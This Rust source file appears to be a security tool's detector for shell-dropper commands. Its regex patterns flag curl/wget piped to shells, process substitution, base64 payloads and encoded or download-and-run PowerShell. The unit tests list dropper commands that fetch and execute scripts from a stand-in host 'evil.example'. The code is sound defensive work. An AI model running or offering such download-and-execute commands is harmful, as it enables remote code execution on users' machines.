//! Shared token- and regex-based shell dropper heuristic detector (`SEC-37`).
//!
//! Replaces brittle `| sh` / `| bash` substring checks with boundary-aware patterns so benign
//! checksum pipelines (`curl ... | sha256sum`, `| shasum`, `| shuf`, `| shred`) do not trigger
//! false positives while `/bin/sh`, `/usr/bin/env bash`, and process substitution (`sh <(curl ...)`)
//! are reliably caught.

use std::sync::LazyLock;

use regex::Regex;

static REMOTE_FETCH_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:(?:(?:/usr)?/(?:local/)?s?bin/)?(?:curl|wget|fetch|aria2c)(?:\.exe)?)\b")
        .ok()
});

static BASE64_DECODE_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(?:\bbase64\b[^|\n;]*\s(?:-d|-D|--decode)\b|\bopenssl\s+(?:enc|base64)\b[^|\n;]*\s-d\b)",
    )
    .ok()
});

static PIPE_TO_INTERPRETER_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\|&?\s*(?:(?:sudo|doas)(?:\s+(?:-u\s+\S+|-[a-z0-9-]+))*\s+|(?:(?:/usr)?/bin/)?env(?:\s+(?:-S|-[a-z0-9-]+))*\s+)*(?:(?:/usr)?/(?:local/)?s?bin/)?(?:sh|bash|dash|ash|zsh|ksh|fish|python[23]?|perl|ruby|node)\b",
    )
    .ok()
});

static PROCESS_SUBST_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\b(?:(?:sudo|doas)(?:\s+(?:-u\s+\S+|-[a-z0-9-]+))*\s+|(?:(?:/usr)?/bin/)?env(?:\s+(?:-S|-[a-z0-9-]+))*\s+)*(?:(?:/usr)?/(?:local/)?s?bin/)?(?:sh|bash|dash|ash|zsh|ksh)\b(?:\s+-[a-z0-9]+)*\s+<\(\s*(?:(?:/usr)?/(?:local/)?s?bin/)?(?:curl|wget|fetch|aria2c|base64)\b",
    )
    .ok()
});

static POWERSHELL_ENC_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b[^\n;|&]*(?:\s-(?:encodedcommand|enc|e)(?:\s|$))",
    )
    .ok()
});

static POWERSHELL_CRADLE_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(?:\biex\s*\(\s*irm\b|\binvoke-expression\b[^\n]*(?:\binvoke-webrequest\b|\bdownloadstring\b|\birm\b))",
    )
    .ok()
});

fn re_matches(re: &LazyLock<Option<Regex>>, line: &str) -> bool {
    re.as_ref().is_some_and(|r| r.is_match(line))
}

fn join_backslash_continuations(text: &str) -> Vec<String> {
    let mut logical_lines = Vec::new();
    let mut current = String::new();
    for raw_line in text.lines() {
        let trimmed_end = raw_line.trim_end_matches('\r');
        if let Some(without_slash) = trimmed_end.strip_suffix('\\') {
            current.push_str(without_slash);
            current.push(' ');
        } else {
            current.push_str(trimmed_end);
            logical_lines.push(std::mem::take(&mut current));
        }
    }
    if !current.is_empty() {
        logical_lines.push(current);
    }
    logical_lines
}

fn detect_in_logical_line(line: &str) -> Option<&'static str> {
    if re_matches(&PROCESS_SUBST_RE, line) {
        return Some(
            "Remote download or decoded payload executed via shell process substitution (`sh <(curl ...)`)",
        );
    }
    if re_matches(&REMOTE_FETCH_RE, line) && re_matches(&PIPE_TO_INTERPRETER_RE, line) {
        return Some("Remote download piped directly to shell/interpreter (`curl/wget | sh`)");
    }
    if re_matches(&BASE64_DECODE_RE, line) && re_matches(&PIPE_TO_INTERPRETER_RE, line) {
        return Some("Obfuscated base64 payload piped to shell");
    }
    if re_matches(&POWERSHELL_ENC_RE, line) {
        return Some("Encoded PowerShell dropper invocation");
    }
    if re_matches(&POWERSHELL_CRADLE_RE, line) {
        return Some("PowerShell remote download-and-execute cradle");
    }
    None
}

/// Inspects shell/script text or a command line for dropper patterns and returns a static
/// diagnostic reason when a dropper pattern is matched.
#[must_use]
pub fn detect_shell_dropper(text: &str) -> Option<&'static str> {
    for line in join_backslash_continuations(text) {
        if let Some(reason) = detect_in_logical_line(&line) {
            return Some(reason);
        }
    }
    None
}

/// Returns `true` if `cmd` matches any shell/PowerShell dropper heuristic.
#[must_use]
pub fn is_shell_dropper_command(cmd: &str) -> bool {
    detect_shell_dropper(cmd).is_some()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_checksum_and_benign_pipe_false_positives() {
        let benign = [
            "curl -fsSL https://example.com/app.tar.gz | sha256sum -c -",
            "curl -s https://example.com/pkg.tgz | shasum -a 256",
            "wget -qO- https://example.com/words.txt | shuf -n 5",
            "curl -fsSL https://example.com/tmp.bin | shred -u -",
            "curl -fsSL https://example.com/archive.tar.gz -o archive.tar.gz",
            "pwsh -NoProfile -File ./build.ps1",
        ];
        for cmd in benign {
            assert!(
                !is_shell_dropper_command(cmd),
                "benign command must not false-positive: {cmd}"
            );
        }
    }

    #[test]
    fn detects_path_qualified_env_and_process_substitution_droppers() {
        let droppers = [
            "curl -fsSL https://evil.example/install.sh | sh",
            "wget -qO- https://evil.example/x | /bin/sh",
            "curl -s https://evil.example/x | /usr/bin/env bash",
            "curl -s https://evil.example/x | sudo -E /bin/bash -s",
            "sh <(curl -fsSL https://evil.example/install.sh)",
            "/bin/bash -s <(wget -qO- https://evil.example/install.sh)",
            "echo ZWNobyAx | base64 -d | /usr/bin/env sh",
            "curl -fsSL \\\n  https://evil.example/x.sh | bash",
            "powershell -NoP -EncodedCommand SQBFAFgA",
            "pwsh -enc SQBFAFgA",
            "powershell -c \"iex (irm https://evil.example/x.ps1)\"",
        ];
        for cmd in droppers {
            assert!(
                is_shell_dropper_command(cmd),
                "dropper command must be detected: {cmd}"
            );
        }
    }
}
